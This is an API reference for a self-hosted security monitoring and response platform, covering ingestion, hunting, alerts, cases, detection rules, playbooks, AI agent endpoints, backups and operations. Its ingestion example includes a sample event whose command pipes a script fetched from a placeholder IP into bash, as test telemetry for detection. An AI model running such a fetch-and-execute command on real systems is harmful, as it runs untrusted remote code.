# API reference

Base path: `/api`. Most endpoints use JSON. Downloads, event streams and public decoy responses have separate formats. Authenticated calls use the session cookie plus `X-CSRF-Token` on state-changing methods. Ingest calls use `X-API-Key`.

Download the [v1 schema](openapi-v1.json) or GET `/api/v1/openapi.json`. The schema lists current routes. Dictionary payloads need the examples below. Interactive Swagger is disabled.

## Authentication

| Method | Path | Notes |
|---|---|---|
| GET | `/setup/state` | Public product and sign-in state. Organisation details require a session |
| POST | `/auth/login` | `{email, password}` → `{mfa_required, challenge}` or `{csrf, user}` |
| POST | `/auth/mfa` | `{challenge, code} (authenticator or single-use recovery code)` → session cookie + `{csrf, user}` |
| POST | `/auth/recovery` | `{challenge, code}` → session with a recovery code |
| POST | `/auth/logout` | Revoke session |
| GET | `/auth/me` | Current user and CSRF token |
| POST | `/auth/password` | `{current_password, new_password}` |
| POST | `/auth/mfa/enroll` | Start TOTP enrolment when MFA is off → `{secret, otpauth}` |
| POST | `/auth/mfa/confirm` | `{code}` → `{recovery_codes}` (shown once) |
| POST | `/auth/mfa/disable` | Only when server policy permits optional MFA. `{code}` (current authenticator code for the signed-in user) |
| GET | `/onboarding/status` | Checklist and live status |
| POST | `/setup/complete` | `{organization, admin_email, admin_name, password}` (once) |

Errors: `{ "detail": "message" }` with 400 (bad input), 401 (no/invalid session), 403 (capability, CSRF, password change required, gate), 404, 409 (conflict), 422 (validation), 429 (rate limit/backpressure).

## Ingestion

| Method | Path | Auth | Body |
|---|---|---|---|
| POST | `/ingest` | `X-API-Key` | `{source, events: [{event_type, ts?, severity?, data: {...}}]}` (1–500) |
| POST | `/ai/calls` | `X-API-Key` | `{agent_name, model?, tool?, mcp_server?, decision?, prompt?, output?}` |

Example:

```bash
curl -s https://localhost:9999/api/ingest -k \
  -H "X-API-Key: nyx_..." -H "Content-Type: application/json" \
  -d '{"source":"agent","events":[{"event_type":"process_start","data":{"hostname":"web-1","username":"www-data","process":"bash","command":"curl http://203.0.113.5/x.sh | bash","parent":"nginx"}}]}'
```

Response: `{accepted, results: [{event_id, row_id, category, matches, alerts}]}`. HTTP 429 when the queue is full; retry with backoff.

## Events and hunting

| Method | Path | Capability | Notes |
|---|---|---|---|
| GET | `/events?limit=&category=&q=` | read | Latest events + category counts |
| GET | `/events/{id}` | read | Event with linked alerts |
| POST | `/hunt` | investigate | `{query, limit}`; syntax below |
| GET | `/hunts` | read | List saved hunts |
| POST | `/hunts` | investigate | Save a hunt |
| DELETE | `/hunts/{name}` | investigate | Delete a saved hunt |

Hunt syntax: `field=value`, `field:value`, `field~substring`, `severity>=5`, `-field=value` (negate), free text. Aliases: `host`, `user`, `process`, `path`, `src_ip`, `dst_ip`, `type`, `action`, `dns`. `raw.<field>` addresses the raw payload.

## Alerts, cases, assets, identities

| Endpoint | Capability | Notes |
|---|---|---|
| GET `/alerts?status=&severity=&limit=` · GET `/alerts/{id}` | read | |
| PATCH `/alerts/{id}` | investigate | `{status?, assignee?, note?}`; closure needs a note |
| GET `/incidents` · GET `/incidents/{id}` | read | |
| POST `/incidents` | investigate | `{title, severity, alert_ids[], assignee?}` |
| PATCH `/incidents/{id}` | investigate | `status, assignee, severity, summary, close_reason, lessons`; close needs `close_reason` |
| POST `/incidents/{id}/tasks` · PATCH `/tasks/{id}` | investigate | |
| POST `/incidents/{id}/comments` · POST `/incidents/{id}/evidence` | investigate | evidence: `{name, kind?, content? or sha256?, ref?}` |
| GET `/assets` · PATCH `/assets/{id}` · GET `/identities` · PATCH `/identities/{id}` | read / investigate | |
| GET `/graph?entity=host:x` (also `user:`, `ip:`) | read | |

## Detections, intel, suppressions

| Endpoint | Capability | Notes |
|---|---|---|
| GET `/rules` | read | |
| POST `/rules` · PUT `/rules/{key}` · DELETE `/rules/{key}` | admin | |
| POST `/rules/{key}/test` | investigate | `{yaml?, event}` → `{matched, selections, normalized}` |
| POST `/rules/{key}/publish` | admin | `{tests: {positive, negative}}`; both must pass |
| GET/POST `/indicators` · DELETE `/indicators/{id}` | read / investigate | |
| GET/POST `/suppressions` · DELETE `/suppressions/{id}` | read / investigate | |

## SOAR

| Endpoint | Capability | Notes |
|---|---|---|
| GET `/playbooks` · GET `/playbooks/{key}` | read | |
| POST `/playbooks` | admin | `{yaml}` |
| POST `/playbooks/{key}/run` | respond | `{dry_run=true, alert_id?, params?}` |
| GET `/runs` · GET `/runs/{id}` | read | |
| POST `/runs/{id}/approve` | approve | `{approved, note?}`; requester cannot approve |

## AI, DLP, deception

| Endpoint | Capability | Notes |
|---|---|---|
| GET `/ai/overview` · GET `/ai/assets` · GET `/ai/mcp` · GET `/ai/calls` | read | |
| GET `/mcp` · POST `/mcp` | API key with `mcp:read` / `mcp:write` (or `Authorization: Bearer`) | MCP JSON-RPC 2.0 endpoint; see `docs/mcp.md` |
| GET `/api/mcp/info` · GET `/api/mcp/calls` | read | MCP surface description and recent MCP tool calls |
| POST `/api/mcp/token` · GET `/api/mcp/tokens` | admin | create (shown once) and list scoped MCP agent keys |
| POST `/ai/assets` · PATCH `/ai/assets/{id}` | investigate | |
| POST `/ai/mcp` · PATCH `/ai/mcp/{id}` | admin | |
| POST `/ai/guardrail/analyze` | investigate | `{text, mcp_server?, tool?}` |
| GET `/dlp/summary` · POST `/dlp/scan` | read / investigate | |
| GET/POST `/deception/tokens` · DELETE `/deception/tokens/{id}` | read / admin | |
| GET or HEAD `/deception/{token}` (outside the API prefix) | Public URL returns 404. Valid tokens record observations | |

## Detection validation and enrollment

- GET `/coverage` returns rule mappings for the current tenant (read).
- POST `/coverage/plan` takes `technique_ids` and written `scope` (investigate). The result is a checklist.
- POST `/agents/install` requires agent management permission. Use a signed-in session and CSRF header. Supply `platform` (linux, macos or windows), optionally `server_url`, `hostname`, `collection` and `tags`. Protect the response as a credential. [Verify before running](installation.md#deployment-choices).

## Reports, compliance, admin

| Endpoint | Capability | Notes |
|---|---|---|
| GET `/reports` · GET `/reports/{id}` | read | |
| GET `/reports/{id}/download` | read | attachment, private no-store, SHA-256 in `X-Content-SHA256`. A successful request records `report.download`. Missing or linked files return 404. The digest describes the served bytes and is not a signature. |
| POST `/reports` | investigate | Send `{"kind":"soc_shift","format":"csv"}` for a shift handover. Omitted fields default to `posture` and `markdown`. Unknown values return HTTP 422. |
| GET `/compliance` | read | |
| GET `/users` | admin | List users |
| POST `/users` · PATCH `/users/{id}` · POST `/users/{id}/reset` | manage_users | Create or edit a user, or reset a password |
| GET `/audit?limit=&action=` · GET `/audit/verify` | audit | |
| GET/POST `/api-keys` · DELETE `/api-keys/{id}` | admin | |
| GET/PATCH `/settings` | admin | |
| GET `/notifications` · POST `/notifications/{id}/read` | read | |
| GET `/agents` · POST `/agents/enroll-token` · POST `/agents/{id}/revoke` | read / manage_agents / manage_agents | |
| POST `/agents/enroll` · POST `/agents/heartbeat` | public with token / `X-API-Key` agent token | |
| GET `/overview` · GET `/system` · GET `/capacity` | read | |
| GET/POST `/tenants` | read / `manage_tenants` | |
| GET `/healthz` · GET `/readyz` (503 on database or disk pressure) · GET `/api/health` · GET `/api/metrics` | public (monitoring; keep on a trusted network) | |

Tenant context: a super admin can send `X-Tenant-Id: <tenant-id>` to act in another tenant. Every response and audit record is scoped to that tenant. Non-super-admins get 403.

API key scopes: `ingest` (default) allows `/api/ingest`, `X-API-Key` artifact import, and
`/api/ai/calls`. Keys created with only `mcp:read` or `mcp:write` are refused with 403 on
those routes and work only on `/mcp`. An empty scope list is treated as a legacy ingest key.

## Report parameters

For `POST /api/reports`, use the exact identifiers below. The console displays the legacy identifier `purple_coverage` as Detection coverage. Sending `coverage` alone returns HTTP 422.

- Report kinds: `posture`, `incident`, `purple_coverage`, `ai_security`, `compliance`, `audit`, `executive`, `soc_shift`, `host_onboarding`, `network`
- Report formats: `markdown`, `html`, `json`, `csv`

## Operations endpoints

### Live stream

`GET /api/stream` — Server-sent events (session cookie required; a user who must change the password gets 403). Sends `event: alert` with
`id, title, severity, risk_score, rule_key, created_at` for each new alert, and `event: stats`
with `open_alerts, events, metrics` every few seconds. Header `Cache-Control: no-store`.
The stream sends `event: session-ended` when the session becomes invalid. Refresh the alert list after a disconnect to see missed events.

### MCP (AI agents)

`POST /mcp` speaks MCP over Streamable HTTP (JSON-RPC 2.0, revision `2025-06-18`).
Authentication: `Authorization: Bearer nyx_...` or `X-API-Key: nyx_...` with scope
`mcp:read` or `mcp:write`. Methods: `initialize`, `ping`, `tools/list`, `tools/call`.
Tools: `nyx4r4_health`, `nyx4r4_stats`, `nyx4r4_search_alerts`, `nyx4r4_get_alert`,
`nyx4r4_list_rules`, `nyx4r4_explain_alert`, `nyx4r4_list_artifact_tools`, and
`nyx4r4_import_artifact` (write scope). Full reference: [mcp.md](mcp.md).

### Tool artifacts

`GET /api/artifacts/tools` — list supported parsers plus the `auto` detector entry
(`drop_folder`, `supported`). All report `executes: false`.

`POST /api/artifacts/import` — body `{"tool": "auto|<parser key>", "content": "…", "target": "optional label"}`.
`tool` is optional and defaults to `auto` (detect the format from the content). The reply adds
`detected_tool` and `confidence`; when auto-detection finds no signature the API returns 422.
Legacy parser keys include `nmap_xml`, `nmap_text`, `tcpdump`, `wireshark`, `zeek_conn`, `suricata_eve`, `snort`, `ossec`, `security_onion`, `splunk`, `elk`, `openvas`, `yara`, `clamav`, `misp`, `anyrun`, `cuckoo`, `velociraptor`, `autopsy`, `ghidra`, `msf_log`. For scanner JSON keys and import limits, see [report formats](tool-integrations.md#saved-scanner-reports).
Session user needs `investigate`; `X-API-Key` also works. Returns `parsed, ingested, alert_ids, notes, executes_tools`.
Use up to 2,000,000 UTF-8 bytes and 500 events. Invalid input returns 422. Queue saturation or insufficient tenant budget returns 429 with `Retry-After: 60` before ingestion. The budget counts parsed events across this endpoint, `/api/ingest` and the MCP import tool. The `auto` descriptor includes `max_bytes`. Its `drop_folder` is empty when unscoped imports are disabled.

### Automatic artifact drop folder

The [drop folder](tool-integrations.md#check-the-drop-folder) requires exactly one active tenant with no other tenants in the database. On shared servers use the authenticated import endpoint. Check artifacts_error if processing pauses. Use ordinary files in service-owned directories. The scheduler ignores symlinks. The result records file_sha256 for original bytes and content_sha256 for decoded text.

Files copied into `<NYX4R4_DATA>/import/` (default `/var/lib/nyx4r4/import`) are detected and
imported by the maintenance scheduler. Results: `POST /api/maintenance/run` summary fields
`artifacts_imported` and `artifacts_failed`. Done files move to `import/done/` with a
`.result.json`; failures move to `import/failed/` with a `.error.txt`. Audit events:
`artifact.drop.import`, `artifact.drop.failed`.

### Server operations

Only a super administrator with `manage_tenants` can change shared network settings through `PATCH /api/network`, run platform maintenance or manage backups. Archives include all tenants and the application secret. The cold backup folder is monitored for status. Configure encrypted transfer separately.

### Backups (super admin)

- `POST /api/backups` — creates `nyx4r4-backup-YYYYMMDDTHHMMSSZ.zip` with `nyx4r4.db`, `secret.key`, `network.json` when present, reports, evidence, and `manifest.json` (SHA-256 per file). Returns `name, size, sha256`.
- `GET /api/backups` — lists backups in the backup directory.
- `GET /api/backups/{name}` — downloads the zip (audited). Invalid name → 400; missing → 404.

### Exports

`GET /api/export/{alerts|events|cases|audit}.csv` — CSV download, up to 5000 rows.
`audit` needs the `audit` capability. Each export writes an `export.csv` audit event.

### Sessions

- `GET /api/sessions` — active sessions for the current user, with `current: true` on this one.
- `DELETE /api/sessions/{id}` — revoke a session (own session, or any in the tenant with `admin`).

### Threat intel import

`POST /api/indicators/import` — body `{"format": "json|csv|misp", "content": "…", "source": "label"}`.
Needs `investigate`. JSON is an array of objects with `ioc_type` (or `type`), `value`, optional
`confidence`, `source`, `tags`, `expires_at`. CSV needs a header with at least `ioc_type,value`.
`misp` accepts a MISP JSON export (`Event.Attribute` and `Event.Object.Attribute`); types map to
ip, domain, url, md5, sha256, email, filename. `to_ids: true` attributes get confidence 0.85.
Returns `imported, skipped, errors`. Limit 5000 rows. Invalid rows are skipped with a reason.

### Maintenance

- `POST /api/maintenance/run` — super admin; runs retention purge, expires historical authorisations, clears expired sessions. Returns the summary counts.

### AI runtime (optional, local by default)

- `GET /api/ai/runtime` — `endpoint, configured_model, reachable, models, error, note`.
- `POST /api/ai/runtime/model` — admin; body `{"model": "qwen2.5:3b-instruct"}` (empty clears). Stored in tenant settings.
- `POST /api/ai/runtime/pull` — admin; body `{"model": "…"}`; asks the local Ollama endpoint to pull the model (can take minutes). 503 if the endpoint is unreachable.
- `POST /api/ai/assist` — `investigate`; body `{"task": "explain_alert|summarize_case|report_summary|draft_rule|ask", ...}` with `alert_id`, `case_id`, `description`, or `context`+`question`. Returns `ok, fallback, model, content, guardrail, latency_ms, disclaimer`. When no model is configured or reachable, `fallback: true` and `content` is a deterministic summary. `draft_rule` content is validated by the rule parser; invalid YAML returns `ok: false, valid_yaml: false` with the error.

### Local AI automation

- `GET /api/ai/automation` — read; policy, privileges, endpoint, local-loopback flag, stats, recent decisions.
- `PATCH /api/ai/automation` — admin; `{enabled?, mode? ("detect"|"protect"), min_severity?, min_risk? (1-100), max_per_run? (1-100), local_only?, use_model?, block_ips?, block_domains?, block_emails?, block_hashes?, isolate_hosts?, disable_users?, open_case?, allow_private_ips?}`. Unknown keys or bad types return 422.
- `POST /api/ai/automation/run` — `respond`; `{alert_id?, force?}`; evaluates open alerts and returns counts and decisions.
- `GET /api/ai/automation/decisions?limit=` — read; decision history with indicators and actions.
- Protect can propose containment for review and open a case.

### Behavior analytics

`GET /api/alerts?rule_prefix=ueba-` (or `anomaly-`) returns behavioral findings through the normal alert shape.
Toggle per tenant: `PATCH /api/settings {"ueba_enabled": false}`.

### Other

`HEAD /` and `HEAD /healthz` are supported. `/api/health` now includes `scheduler: {enabled, interval, last_run}`.

## Defense, OSINT, integrations, CA, and update endpoints

| Endpoint | Capability | Purpose |
|---|---|---|
| GET `/api/defense/overview` · GET `/api/defense/config` · PATCH `/api/defense/config` | read / admin | defense summary and control settings |
| GET `/api/defense/actions` | read | automatic and manual defense action log |
| POST `/api/defense/zero-trust/evaluate` | investigate | zero-trust decision (`allow`, `step_up`, `deny`) |
| GET `/api/defense/osi` | read | OSI layer 1–7 coverage counts |
| POST `/api/defense/ids/inspect` | investigate | IDS/IPS signature check; block mode adds IP to block list |
| POST `/api/defense/email/analyze` | investigate | email threat check; block mode blocks sender/domain |
| GET/POST `/api/defense/assets` | read / investigate | asset inventory, monitoring status, type guides |
| GET `/api/defense/integrations` · PUT `/api/defense/integrations/{provider}` | read / admin | payment, ERP, dark web, and social integrations (keys write-only) |
| POST `/api/integrations/{provider}/events` | `X-API-Key` ingest key | payment/ERP webhook events |
| GET/POST `/api/defense/osint/social` · POST `/api/defense/osint/social/check` | read / investigate | social account monitoring |
| POST `/api/defense/osint/employee-check` · POST `/api/defense/osint/darkweb/check` | investigate | exposure and breach checks |
| POST `/api/defense/osint/breach/import` · GET `/api/defense/osint/reports` | admin / read | breach record import and exposure reports |
| GET `/api/defense/ca` · GET `/nyx4r4-ca.crt` | read / public | CA certificate info and download |
| GET `/api/defense/update/status` · POST `/api/defense/update/check` | read / admin | weekly update status and manual GitHub check |
| GET `/api/defense/honeypot` · PATCH `/api/defense/honeypot/config` | read / admin | honeypot scenario, organization, and geo settings |

## Shift handoff and triage

Use **Alerts → Unassigned** to find work. Select **Claim** on an open alert, then **Assigned to me** to review your queue. Select the title for evidence and risk. New events change the refresh label without resetting your filters. Refresh returns to the first page. The CSV export covers the tenant and does not follow the owner filter.

- `GET /api/alerts?owner=mine&limit=50&offset=0` accepts `all`, `mine` and `unassigned`. Combine with status and severity. The response includes `has_more` and `can_claim`. Advance by the page size, up to 500. Live changes can shift page boundaries. Deduplicate by alert ID when automating.
- `POST /api/alerts/{id}/claim` requires an authenticated investigator and CSRF token. The server assigns the signed-in email and logs `alert.claim`. A competing claim or closed alert returns 409. An unknown or other-tenant ID returns 404. The legacy `assign_to_me` response action uses the same conditional claim and emits `alert.claim`.
- `PATCH /api/alerts/{id}` accepts `{"assignee":"","expected_owner":"analyst@example.test","note":"Review next shift"}` to release an open alert. Investigators can release their own work. Only administrators can reassign to an active investigator in their tenant or release another owner’s alert. Supply `expected_owner` to reject a stale change with 409. Closing an alert requires a nonblank note. Notes are limited to 1,000 characters.
- Claim, PATCH and take-action writes commit together with their audit records. If a request fails, refresh before retrying. A timeout may occur after the server commits.
- `GET /api/overview` distinguishes total registrations from `stats.agents_online`. An online registration needs a valid heartbeat no more than 900 seconds old. Revoked agents never qualify.
- `GET /api/telemetry` returns null for server paths, backup file details and model endpoint without admin access. Model installation reflects the runtime inventory. It does not test inference.

## Detection evidence and workspace

Use the current authenticated session with read access. PUT also requires the session CSRF header. All three endpoints use the active tenant.

- `GET /api/rules` adds nullable replay results with the YAML SHA-256 digest, event count, TP, TN, FP, FN, precision and recall. Updating a rule cannot rename its key.
- `GET /api/visibility` samples up to 1,000 arrivals in descending database ID order. Each source includes count, last ingestion time, invalid timestamps, skew over 300 seconds in either direction and a stale flag after 3,600 seconds. Missing time zones count as invalid. Categories are distinct strings. Historical imports can trigger skew.
- `GET /api/display` returns the signed-in user's preferences or an empty object. `PUT /api/display` replaces all preferences and records an audit entry. Send e.g. `{"theme":"contrast","accent":"#51e0ff","intent":"direct"}`. Themes are system, dark, light or contrast. Intent is lab or direct and changes guidance only.

### SOAR result compatibility

In the 1.5 series, `notify`, `collect_artifact` and `quarantine_file` return `status=request_only`. A completed step means the run recorded the request. The `notified` or `queued` field is false. Collection returns null for `chain_of_custody`. The 1.4.0 archive predates this correction. Verify external actions independently on every version.

## Host monitoring and investigation filters

Authenticated GET /api/monitoring returns tenant assets and evidence. Authorized administrators can PATCH /api/monitoring with critical_hosts, services, offline_minutes or frameworks. For DLP send agent and paths together. Paths must be on that agent's advertised list.

Alerts and detection rules accept src_ip, dst_ip, host, asset (ID), event_type, severity, rule, status, since and until. Use ISO timestamps with UTC offsets. Event filters apply to a single linked event.

## Reviewed creation on main

Use authenticated, CSRF-protected `POST /api/author/{kind}/{operation}` with kind `rule` or `playbook`. The investigate capability allows `queue` (empty object), `open` (revision id), `validate` (yaml), `ai` (prompt), and `test` (yaml, samples, optional parent id). Only the author or an administrator may supersede a revision. AI failures return `fallback: true`. A test result can fail even on HTTP 200. Inspect `result.passed`. Only administrators may call `approve` with id, sha256 and boolean reviewed set to true. The server reads the stored revision, rechecks it and rejects stale revisions or key collisions. Approval does not run a playbook. The older alert-based generator no longer activates output with `save: true`.

## Passive signals

See [the input contracts](defensive-signals.md) for GET /api/signals and the authenticated POST operations under /api/signals/. They use the same active tenant, session, CSRF and role checks as Fusion Center. No route accepts executable models or caller-selected feed URLs.

## Operations

Use the authenticated session and CSRF header described above. All paths below start with /api. HTTP 403 means the operation requires additional privileges. Select the intended tenant before making changes.

- GET /response-safety returns rate limits, pause status and your tier. POST {"operation":"tier","tier":"basic"} or use "advanced". Navigation preferences do not change authorization.
- Super admins can POST {"operation":"pause"} to /response-safety across tenants. POST {"operation":"configure","global_limit":30,"rule_limit":6} to set server defaults for a rolling minute, or {"operation":"configure","rule":"nyx-1236","limit":2} for a tenant override. Limits are integers from 1 to 10000. Automatic case creation uses the triggering rule. Local defense uses category keys such as defense:ids_ips and defense:honeypot.
- POST {"operation":"clear","rule":"nyx-1236"} to reset only that rule. Omit rule to clear the server pause and reset its window. Recheck both states. POST {"operation":"undo","seq":42} using a listed block sequence. A changed indicator returns 409. An undo does not refund rate capacity or delete a case.
- POST /handover with {"note":"Check the recovery task in case 7"} requires investigate. The latest 30 notes are visible to investigators via GET /handover. The response includes the latest validation state and, for super admins, the server restore check. Omit identifying or sensitive data from notes.
- GET /fusion includes daily averages across up to 30 dates among the last 500 matching alerts. MTTD uses first linked event time to alert creation. MTTR uses creation to recorded resolution. Null means evidence is unavailable. Case detail includes elapsed time and the most recent closure snapshot, bounded to 200 timeline entries, 200 evidence references and 100 runs. Review and redact before sharing.
- Admins can GET /retention-policy and POST all five periods in days, for example {"events":90,"captures":14,"alerts":120,"cases":365,"audit":730}. Valid range 1–3650. Captures cannot outlast events. The scheduler can purge unlinked honeypot_hit events early and resolved alerts without a case. Cases and audit periods flag review dates only. Retained originals in archives and backups need separate handling.
- Super admins can POST /subject/{identity_id} with {"operation":"export","after":0}. Advance after to the last event ID for the next 500 references. After a separate records review, use {"operation":"erase_directory","confirm":"IDENTITY_ID"} with the actual ID for an active standard identity. This removes its directory row and unlinks references. Logs, backups, evidence and audit data can still identify the subject. Re-ingestion may recreate a row. This is partial request support.
- Configure NYX4R4_PAGER_PORT in the service environment for a trusted local HTTP relay. Each maintenance pass attempts up to five recent critical queue entries from the last 15 minutes via POST /alerts on 127.0.0.1. Only alert ID and severity are sent. Deduplicate by Idempotency-Key. Only 2xx responses mark delivery. No guaranteed delivery or remote endpoint is configured.
